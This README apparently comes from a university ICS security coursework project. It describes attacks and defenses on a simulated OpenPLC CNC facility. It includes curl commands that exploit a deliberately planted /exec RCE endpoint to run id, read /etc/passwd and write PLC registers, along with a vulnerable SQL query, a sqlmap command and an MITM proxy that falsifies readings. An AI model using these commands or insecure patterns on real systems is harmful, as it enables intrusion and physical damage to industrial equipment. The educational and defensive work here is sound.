# GarudaMFG ICS Security Project

**ELEC0138 Security and Privacy — UCL 2025/2026**

Resilient Security: Threat Modeling and Defensive Strategies for GarudaMFG Ltd Smart Manufacturing Facility

---

## 📋 Project Overview

This project demonstrates ICS/SCADA security vulnerabilities and defenses in an OpenPLC-based OT environment simulating a CNC manufacturing facility. It includes three attack scenarios and corresponding defensive measures.

| Field | Detail |
|-------|--------|
| Course | ELEC0138 Security and Privacy |
| University | University College London (UCL) |
| Scenario | Smart manufacturing facility with CNC machines |
| Focus | ICS/SCADA security — attacks and defenses on Modbus/TCP |

---

## 📁 File Structure

| File | Purpose | Used In |
|------|---------|---------|
| `cnc_read.py` | Read PLC registers — displays current CNC values | Reconnaissance |
| `cnc_attack.py` | **Attack 1** — writes dangerous values to PLC registers | Attack 1 |
| `cnc_restore.py` | Restore PLC registers to safe operational values | Recovery |
| `cnc_dashboard.py` | Rich terminal HMI dashboard with attack detection | Monitoring |
| `modbus_proxy.py` | **Attack 2** — MITM proxy that falsifies sensor readings | Attack 2 |
| `vulnerable_app.py` | **Attack 3** — Flask app with SQLi + RCE vulnerabilities | Attack 3 |
| `secure_app.py` | **Defense 3** — Patched Flask app (parameterised queries, no RCE) | Defense 3 |
| `factory.db` | SQLite database for Flask dashboard | Both apps |

---

## ⚙️ Requirements

### Software Dependencies

```bash
# Python 3.11+
pip install pymodbus==2.5.3 --break-system-packages
pip install flask
pip install rich
```

> ⚠️ **CRITICAL:** Always use `pymodbus==2.5.3` — newer versions (3.x) have breaking API changes and the `unit=` keyword was removed.

### Hardware/VM Setup

| Device | OS | Role | Default IP |
|--------|-----|------|------------|
| Attacker Machine | macOS/Windows/Kali | Run attack scripts | Variable |
| OpenPLC VM | Ubuntu (VirtualBox) | CNC PLC Target | 10.193.14.154 |
| Kali Linux VM | Kali (VirtualBox) | MITM Attacker | 172.24.222.200 |

---

## 🔴 Attack Scenarios

### Attack 1: Direct Modbus Register Manipulation

Exploits the lack of authentication in Modbus/TCP to directly write dangerous values to PLC registers.

```bash
python cnc_attack.py
```

**What it does:**
- Connects to OpenPLC on port 502/5020
- Reads current register values (before attack)
- Writes dangerous values:
  - Spindle RPM: 60000 (safe max ~12000)
  - Feed Rate: 60000 mm/min (safe max ~10000)
  - Coolant: OFF (0)
- Verifies tampered values (after attack)

**Configuration:**
```python
PLC_IP = '172.24.222.154'  # Change to your OpenPLC IP
port = 502                  # Or 5020 depending on config
```

---

### Attack 2: Man-in-the-Middle Proxy

Deploys a proxy that intercepts Modbus traffic and falsifies sensor readings sent to the HMI dashboard.

```bash
# On Kali VM
python modbus_proxy.py
```

**What it does:**
- Listens on port 5020 for dashboard connections
- Forwards requests to real PLC
- Intercepts responses and replaces actual RPM with fake safe value (3000)
- Operator sees normal readings while CNC operates dangerously

**Configuration:**
```python
LISTEN_HOST = '0.0.0.0'
LISTEN_PORT = 5020
PLC_IP      = '192.168.56.10'  # Real PLC IP
PLC_PORT    = 502
FAKE_RPM    = 3000              # Falsified value shown to operator
```

**Dashboard setup for Attack 2:**
```python
# In cnc_dashboard.py, point to proxy instead of PLC
PLC_IP = '172.24.222.200'  # Kali proxy IP
PORT   = 5020
```

---

### Attack 3: IT-to-OT Lateral Movement

Exploits web application vulnerabilities to pivot from IT network to OT network.

```bash
# Start vulnerable app on target (Mac/Linux)
python vulnerable_app.py
```

**Vulnerabilities in `vulnerable_app.py`:**

1. **SQL Injection** in `/search` endpoint:
   ```python
   # VULNERABLE - direct string formatting
   query = f"SELECT * FROM logs WHERE machine='{q}'"
   ```

2. **Remote Code Execution** via `/exec` endpoint:
   ```python
   @app.route('/exec')
   def execute():
       cmd = request.args.get('cmd', '')
       output = os.popen(cmd).read()
       return f'<pre>{output}</pre>'
   ```

**Attack chain:**
```bash
# Step 1: SQL Injection
sqlmap -u 'http://TARGET:8000/search?q=test' --dbs

# Step 2: Remote Code Execution
curl 'http://TARGET:8000/exec?cmd=id'
curl 'http://TARGET:8000/exec?cmd=cat%20/etc/passwd'

# Step 3: Pivot to PLC (upload and run attack script)
curl 'http://TARGET:8000/exec?cmd=python3%20-c%20"from%20pymodbus.client.sync%20import%20ModbusTcpClient;c=ModbusTcpClient(PLC_IP,port=5020);c.connect();c.write_register(0,9999,unit=1);c.close()"'
```

---

## 🟢 Defense Mechanisms

### Defense 1: iptables Firewall

Whitelist only authorized IPs to access Modbus port.

```bash
# On OpenPLC VM
sudo iptables -F
sudo iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -p tcp -s 10.193.14.219 --dport 5020 -j ACCEPT  # Allow HMI
sudo iptables -A INPUT -p tcp --dport 5020 -j LOG --log-prefix 'MODBUS_BLOCKED: '
sudo iptables -A INPUT -p tcp --dport 5020 -j DROP
```

**Counters:** Attack 1 (unauthorized Modbus access)

---

### Defense 2: stunnel TLS Encryption

Wraps Modbus traffic in TLS encryption to prevent MITM attacks.

**OpenPLC VM (server) — `/etc/stunnel/stunnel.conf`:**
```ini
[modbus-server]
accept = 0.0.0.0:5021
connect = 127.0.0.1:5020
cert = /etc/stunnel/plc.pem
```

**Windows/Client — `stunnel.conf`:**
```ini
client = yes
verify = 0

[modbus-client]
accept = 127.0.0.1:5022
connect = 10.193.14.154:5021
```

**Dashboard setup for Defense 2:**
```python
# In cnc_dashboard.py, connect via local stunnel
PLC_IP = '127.0.0.1'
PORT   = 5022
```

**Counters:** Attack 2 (MITM proxy sees only ciphertext)

---

### Defense 3: Secure Application

Replace `vulnerable_app.py` with `secure_app.py`:

```bash
python secure_app.py
```

**Security improvements:**

1. **Parameterised SQL queries** (prevents SQLi):
   ```python
   # SECURE - parameterised query
   query = "SELECT * FROM logs WHERE machine LIKE ?"
   c.execute(query, (f'%{q}%',))
   ```

2. **Removed `/exec` endpoint** (prevents RCE):
   - The entire `/exec` route is removed from `secure_app.py`

**Counters:** Attack 3 (SQLi and RCE)

---

## 📊 Monitoring Dashboard

The `cnc_dashboard.py` provides a real-time Rich terminal interface showing:

- Current spindle RPM, feed rate, and coolant status
- Visual progress bars with safe limits
- **ATTACK DETECTED** alerts when values exceed safe thresholds
- Event log with change tracking

```bash
python cnc_dashboard.py
```

**Safe limits configured:**
```python
SAFE_LIMITS = {
    'spindle_rpm': 12000,   # Max safe RPM
    'feed_rate':   10000,   # Max safe mm/min
    'coolant_on':  1,       # Must be ON during operation
}
```

---

## 🔧 Utility Scripts

### Read PLC Registers
```bash
python cnc_read.py
```
Displays current values of all 10 CNC registers.

### Restore Safe Values
```bash
python cnc_restore.py
```
Restores PLC to safe operational state:
- Spindle: 3000 RPM
- Feed Rate: 1000 mm/min
- Coolant: ON

---

## 🌐 Network Configuration Quick Reference

| Scenario | PLC_IP | PORT |
|----------|--------|------|
| Normal operation | 10.193.14.154 | 5020 |
| Attack 2 (via proxy) | 172.24.222.200 | 5020 |
| Defense 2 (via stunnel) | 127.0.0.1 | 5022 |

---

## ⚠️ Troubleshooting

| Issue | Cause | Fix |
|-------|-------|-----|
| `Connected: False` | PLC not started or wrong port | Start PLC in web UI (port 9090), verify port 5020 |
| `unit= keyword error` | Wrong pymodbus version | `pip install pymodbus==2.5.3 --force-reinstall` |
| sqlmap says "not injectable" | secure_app.py is running | Stop it, run vulnerable_app.py |
| Kali can't reach PLC | Network not configured | `sudo ip link set eth0 up && sudo ip addr add 172.24.222.200/24 dev eth0` |
| Negative values in PLC | INT overflow (value > 32767) | Use UINT type in ST program |

---

## 📚 References

- [MITRE ATT&CK for ICS](https://attack.mitre.org/matrices/ics/)
- [OpenPLC Project](https://openplcproject.com/)
- [Modbus Protocol Specification](https://modbus.org/)
- [IEC 62443 Industrial Security Standard](https://www.iec.ch/)
- [NIST SP 800-82 Guide to OT Security](https://csrc.nist.gov/publications/detail/sp/800-82/rev-3/final)

---

## ⚖️ Disclaimer

This project is for **educational purposes only** as part of UCL ELEC0138 coursework. All attacks were performed in an isolated lab environment with no connection to real manufacturing systems. Do not use these techniques on systems without explicit authorization.

---

## 📝 License

Educational use only — UCL ELEC0138 Security and Privacy 2025/2026
